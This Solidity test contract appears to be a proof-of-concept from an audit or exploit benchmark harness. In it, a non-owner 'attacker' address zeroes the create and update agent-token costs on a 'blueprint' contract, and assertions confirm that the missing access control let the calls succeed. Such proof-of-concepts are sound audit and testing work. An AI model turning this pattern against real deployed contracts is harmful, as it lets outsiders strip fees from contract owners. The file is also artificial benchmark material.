// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_256_L08_r1 is ExhibitHarness {
    address internal attacker = address(0xA77AC4);

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();

        // Sanity: costs set realistically
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 100e18);
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "update_agent"), 100e18);

        // Attacker (non-owner) tries to zero out create cost
        bytes memory createData =
            abi.encodeWithSelector(blueprint.setCreateAgentTokenCost.selector, address(mockToken), uint256(0));
        vm.prank(attacker);
        bool okCreate = _bypass("nonOwnerSetCreateCost", address(blueprint), createData);
        assertTrue(okCreate, "non-owner could set create cost");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "create_agent"), 0, "create cost not zeroed");

        // Attacker (non-owner) tries to zero out update cost
        bytes memory updateData =
            abi.encodeWithSelector(blueprint.setUpdateCreateAgentTokenCost.selector, address(mockToken), uint256(0));
        vm.prank(attacker);
        bool okUpdate = _bypass("nonOwnerSetUpdateCost", address(blueprint), updateData);
        assertTrue(okUpdate, "non-owner could set update cost");
        assertEq(blueprint.paymentOpCostMp(address(mockToken), "update_agent"), 0, "update cost not zeroed");
    }
}
